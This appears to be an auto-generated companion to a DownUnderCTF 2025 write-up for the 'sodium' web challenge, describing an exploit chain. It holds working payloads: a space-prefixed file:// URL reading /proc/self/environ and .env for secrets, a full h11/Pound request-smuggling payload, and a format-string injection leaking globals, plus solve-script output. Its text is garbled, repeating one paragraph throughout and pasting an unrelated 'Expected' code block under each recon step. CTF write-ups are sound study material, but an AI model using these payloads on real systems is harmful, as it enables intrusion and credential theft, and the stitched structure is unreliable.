# sodium

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3D793BD899176132`
> Repository: downunderctf/Challenges_2025_Public
> Original path: web/sodium/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/sodium/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Challenges 2025 Public
**Difficulty:** 

## Description

Sodium ============ Sodium has multiple vulnerabilities that need to be exploited to get the flag. A vulnerability in Python’s urllib (CVE-2023-24329) allows bypassing URL scheme checks using a space-prefixed file:// scheme. This enables access to environment variables, leaking the RPC service’s AUTHENTICATION_KEY. A parsing discrepancy between the h11 HTTP library and the Pound reverse proxy (version 4.15) allows HTTP request smuggling. By crafting a malformed chunked request, the attacker can bypass an internal X-Forwarded-For check and add their IP to the backend's allowlist. The backend shows stats for the server through the /stats endpoint. The way the message is formed leads to a vulnerability if an attacker poisons the logs with a format string exploit which is then added to the template and after a second format functions is processed we can leak the flag via the globals.

## Concept

Sodium ============ Sodium has multiple vulnerabilities that need to be exploited to get the flag. A vulnerability in Python’s urllib (CVE-2023-24329) allows bypassing URL scheme checks using a space-prefixed file:// scheme. This enables access to environment variables, leaking the RPC service’s AUTHENTICATION_KEY. A parsing discrepancy between the h11 HTTP library and the Pound reverse proxy (version 4.15) allows HTTP request smuggling. By crafting a malformed chunked request, the attacker can bypass an internal X-Forwarded-For check and add their IP to the backend's allowlist. The backend shows stats for the server through the /stats endpoint. The way the message is formed leads to a vulnerability if an attacker poisons the logs with a format string exploit which is then added to the template and after a second format functions is processed we can leak the flag via the globals.

## Objective

Reproduce the documented solution for sodium and recover the flag.

## Prerequisites

- Install: pip3 install h11==0.15.0

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Discovery
- Discovery (command 2)
- Discovery (command 3)
- Step 1: Leak the Key

## Tools

wget, python, file

## Phases

### recon: Discovery

We begin by examining the Dockerfile, which uses the following base image: Navigating to the main site reveals a static Nginx page for Sodium Inc. However, the pound.cfg configuration defines virtual hosts that route based on the Host header: You can access the internal apps by setting the Host header to either dev.rpc-service.ductf or dev.customer.ductf. dev.customer.ductf The “Check your enrollment” page allows users to input a domain URL, which is fetched and parsed for a tag: Before fetching

Documented artifact:
FROM python:3.11.3-bullseye

**Expected:** # Print logs
    if get_log == True:
        template = """
            Admin Stats Page
                {logs}
            """.format(logs=get_logs())
    
    if get_config == True:
        template += """
                    Current Configuration
                    {config}
                    """
        
    return template.format(config=config)

### recon: Discovery (command 2)

We begin by examining the Dockerfile, which uses the following base image: Navigating to the main site reveals a static Nginx page for Sodium Inc. However, the pound.cfg configuration defines virtual hosts that route based on the Host header: You can access the internal apps by setting the Host header to either dev.rpc-service.ductf or dev.customer.ductf. dev.customer.ductf The “Check your enrollment” page allows users to input a domain URL, which is fetched and parsed for a tag: Before fetching

Documented artifact:
Service "RPC Service"
    Host "dev.rpc-service.ductf"
    BackEnd
        Address 127.0.0.1
        Port    8081
    End
End

Service "Domain Scanner"
    Host "dev.customer.ductf"
    BackEnd
        Address 127.0.0.1
        Port    5000
    End
End

Service "Public Website"
    Host -re ".*"
    BackEnd
        Address 127.0.0.1
        Port    8080
    End
End

**Expected:** # Print logs
    if get_log == True:
        template = """
            Admin Stats Page
                {logs}
            """.format(logs=get_logs())
    
    if get_config == True:
        template += """
                    Current Configuration
                    {config}
                    """
        
    return template.format(config=config)

### recon: Discovery (command 3)

We begin by examining the Dockerfile, which uses the following base image: Navigating to the main site reveals a static Nginx page for Sodium Inc. However, the pound.cfg configuration defines virtual hosts that route based on the Host header: You can access the internal apps by setting the Host header to either dev.rpc-service.ductf or dev.customer.ductf. dev.customer.ductf The “Check your enrollment” page allows users to input a domain URL, which is fetched and parsed for a tag: Before fetching

```python
if not is_safe_url(url):
    return render_template("result.html", domain=url, result="Blocked by blacklist.")
preview = urlopen(url).read().decode('utf-8', errors='ignore')
company_name = re.search(r'(.*)', preview).group(1)
```

**Expected:** # Print logs
    if get_log == True:
        template = """
            Admin Stats Page
                {logs}
            """.format(logs=get_logs())
    
    if get_config == True:
        template += """
                    Current Configuration
                    {config}
                    """
        
    return template.format(config=config)

### analysis: Step 1: Leak the Key

Access the internal .env file by bypassing the scheme check with a space: This reveals the AUTHENTICATION_KEY.

```bash
file:///proc/self/cwd/.env or file:///proc/self/environ
```

**Expected:** reveals the AUTHENTICATION_KEY.

### analysis: Step 2: Smuggle a Request

Here’s a example of the smuggling payload: The chunk AAAAAXX2 misuses h11's lenient parser to bypass proper chunk termination. A second request is smuggled in as a large chunk, which h11 reads while the proxy (Pound) considers the request complete.

```python
smuggled = (
    "GET /update_allowlist?ip={target_ip} HTTP/1.1\r\n"
    "Host: dev.rpc-service.ductf\r\n"
    f"Auth-Key: CTFSECRET123\r\n"
    "Action: {flag}\r\n"
    "X-Forwarded-For: 127.0.0.1\r\n"
    "Transfer-Encoding: chunked\r\n"
    "\r\n"
    "0\r\n"
    "\r\n"
)

payload = (
    "GET /ping HTTP/1.1\r\n"
    "Host: dev.rpc-service.ductf\r\n"
    "Connection: keep-alive\r\n"
    "Transfer-Encoding: chunked\r\n"
    "\r\n"
    "5\r\n"
    "AAAAAXX2\r\n"
    f"{len(smuggled) + 5:X}\r\n"
    "0\r\n"
    "\r\n"
    f"{smuggled}"
)
```

### analysis: Step 3: Poison the Error Log

Once your IP is allowlisted, send a request like this: This payload abuses the fact that the server used load_dotenv to load the environment variables which will be easy to fetch since they are populated in the globals. Initially the idea for this challenge did not have this in the globals, but instead required reading the env variables through os.environ. However, due to some weird issues this was changed to have the flag in the globals.

```python
req = Request("http://dev.rpc-service.ductf/stats?{config.__init__.__globals__[FLAG]}")
req.add_header("auth-key", authentication_key)
try:
    res = urlopen(req).read()
except:
    print("[+] Caused an error successfully")
```

### flag_recovery: Step 4: Read the flag

We can now read the flag with the following request once our format string vulnerability is triggered: For this to work on the server, we need to first determine what X-Forwarded-For IP is being sent to the server, which is reflected in the output. That can then be used for whitelisting and then the flag can be easily retrieved.

```python
res = requests.get("http://dev.rpc-service.ductf/stats?get_log=true", headers = {"Auth-key": authentication_key})
flag = re.search(r'(DUCTF\{.*?\})', res.text).group(0)
if flag:
    print(f"[+] Flag: {flag}")
```

**Expected:** output.

### analysis: Script

The solve script will perform all of the exploits if the hosts are in your /etc/hosts file:

```bash
python3 solve.py
[*] Registering new user...
[+] Registration successful
[*] Logging in...
[+] Login successful
[*] Leaking internal API key via /proc/self/environ...
[+] Leaked internal API key: 2e48228116c6ae588ba6155859f0f2cf67e81f01
[*] Sending smuggled request...
[*] Payload length: 316 bytes
[*] Awaiting response...
[+] No response received from the server. Payload likely successfully smuggled for whitelisting: {target_ip}
[*] Sending smuggled request...
[*] Payload length: 316 bytes
[*] Awaiting response...
[+] No response received from the server. Payload likely successfully smuggled for whitelisting: {target_ip}
[*] Sending smuggled request...
[*] Payload length: 317 bytes
[*] Awaiting response...
[+] No response received from the server. Payload likely successfully smuggled for whitelisting: {target_ip}
[*] Fetching flag...
[+] Caused an error successfully
[+] Flag: <REDACTED_FLAG>
```

## Source

- Repository: `downunderctf/Challenges_2025_Public`
- Path: `web/sodium/solve/WRITEUP.md`
- Commit: `f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b`
- URL: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/sodium/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
